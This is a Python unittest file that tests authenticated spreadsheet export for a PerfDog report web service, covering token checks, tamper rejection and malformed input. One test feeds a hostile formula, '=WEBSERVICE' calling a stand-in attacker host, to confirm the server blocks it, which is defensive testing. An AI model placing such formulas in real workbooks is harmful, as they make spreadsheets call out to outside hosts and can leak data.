# -*- coding: utf-8 -*-
"""Authenticated single/multi-account Univer export against an isolated mock-report HTTP service."""
import copy
import io
import unittest
from unittest.mock import patch
import requests
from openpyxl import load_workbook
import app as web
from perfdog_mcp import McpAuthError
from tests import test_multi_accounts as helpers


def source_snapshot(table):
    cells={0:{},1:{}}
    for c,col in enumerate(table['columns']):
        cells[0][c]={'v':col.get('group') or '', 'custom':{'pdHeader':'group','pdColumn':col['id']}}
        cells[1][c]={'v':col['label'],'custom':{'pdHeader':'label','pdColumn':col['id']}}
    for r,row in enumerate(table['rows'],2):
        cells[r]={}
        for c,col in enumerate(table['columns']):
            item=row['cells'][c]
            cells[r][c]={'v':item['v'] if col['kind']=='metric' else item['t'],'custom':{'pdRow':row['key'],'pdColumn':col['id']}}
    source={'id':'pd-source','name':'原始数据','rowCount':100,'columnCount':26,'cellData':cells}
    analysis=copy.deepcopy(source);analysis['id']='pd-analysis';analysis['name']='分析'
    for row in analysis['cellData'].values():
        for item in row.values():item.pop('custom',None)
    analysis['cellData'][9]={0:{'f':'=SUM(1,2,3)'}}
    return {'sheetOrder':['pd-source','pd-analysis'],'styles':{},'sheets':{'pd-source':source,'pd-analysis':analysis}}


class UniverHttpTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):helpers.MultiHttpTests.setUpClass.__func__(cls)
    @classmethod
    def tearDownClass(cls):helpers.MultiHttpTests.tearDownClass.__func__(cls)
    def setUp(self):
        helpers.MultiHttpTests.setUp(self)
        def fetch(token,ids):
            allowed={'token-a':{'r1'},'token-b':{'r2'}}
            if token not in allowed or any(r not in allowed[token] for r in ids):
                raise McpAuthError('报告不在当前账号权限范围')
            return [helpers._rep(r) for r in ids]
        self.reports_patch=patch.object(web.STORE,'require',side_effect=fetch)
        self.reports_patch.start()
    def tearDown(self):
        self.reports_patch.stop();helpers.MultiHttpTests.tearDown(self)
    def body(self,multi=False):
        headers=self.headers if multi else {'X-PerfDog-Token':'token-a'}
        selection=[{'report_id':'r1','all':True}]
        if multi:selection=[{'report_id':'r1','all':True,'account_id':self.ids[0]},{'report_id':'r2','all':True,'account_id':self.ids[1]}]
        body={'platform':'Android','selection':selection,'template':{'platform':'Android','columns':['info:account','info:case_name','fps_avg'],'rules':[],'tiers':[]}}
        response=requests.post(self.base+('/api/multi/table' if multi else '/api/table'),json=body,headers=headers,timeout=10)
        self.assertEqual(response.status_code,200,response.text)
        table=response.json();body.update(row_keys=[r['key'] for r in table['rows']],column_ids=[c['id'] for c in table['columns']],snapshot=source_snapshot(table))
        return body,headers
    def export(self,body,headers,multi=False):
        return requests.post(self.base+('/api/multi/univer/export' if multi else '/api/univer/export'),json=body,headers=headers,timeout=10)
    def test_single_export_rebuilds_authorized_source(self):
        b,h=self.body();r=self.export(b,h);self.assertEqual(r.status_code,200,r.text[:200])
        w=load_workbook(io.BytesIO(r.content));self.assertEqual(w['分析']['A10'].value,'=SUM(1,2,3)');self.assertTrue(w['原始数据'].protection.sheet);self.assertEqual(r.headers['X-Workbook-Sheets'],'2')
    def test_multi_export_uses_selected_account_identity(self):
        b,h=self.body(True);r=self.export(b,h,True);self.assertEqual(r.status_code,200,r.text[:200])
        w=load_workbook(io.BytesIO(r.content));self.assertEqual([w['原始数据'].cell(r,1).value for r in (3,4)],['张三','李四'])
    def test_missing_token_is_unauthorized(self):
        b,_=self.body();self.assertEqual(self.export(b,{}).status_code,401)
    def test_other_token_cannot_export_cached_report(self):
        b,_=self.body();self.assertEqual(self.export(b,{'X-PerfDog-Token':'token-b'}).status_code,401)
    def test_multi_main_token_must_be_in_accounts(self):
        b,h=self.body(True);h=dict(h,**{'X-PerfDog-Token':'intruder'});self.assertEqual(self.export(b,h,True).status_code,400)
    def test_source_and_identity_tampering_is_rejected(self):
        b,h=self.body();b['snapshot']['sheets']['pd-source']['cellData'][2][2]['v']=999
        self.assertEqual(self.export(b,h).status_code,400)
    def test_malformed_snapshot_and_missing_projection_are_rejected(self):
        b,h=self.body();b['snapshot']['styles']=[];self.assertEqual(self.export(b,h).status_code,400)
        b,h=self.body();b.pop('row_keys');self.assertEqual(self.export(b,h).status_code,400)
    def test_unsafe_analysis_formula_is_rejected(self):
        b,h=self.body();b['snapshot']['sheets']['pd-analysis']['cellData'][9][0]['f']='=WEBSERVICE("https://evil.invalid")';self.assertEqual(self.export(b,h).status_code,400)

if __name__=='__main__':unittest.main()
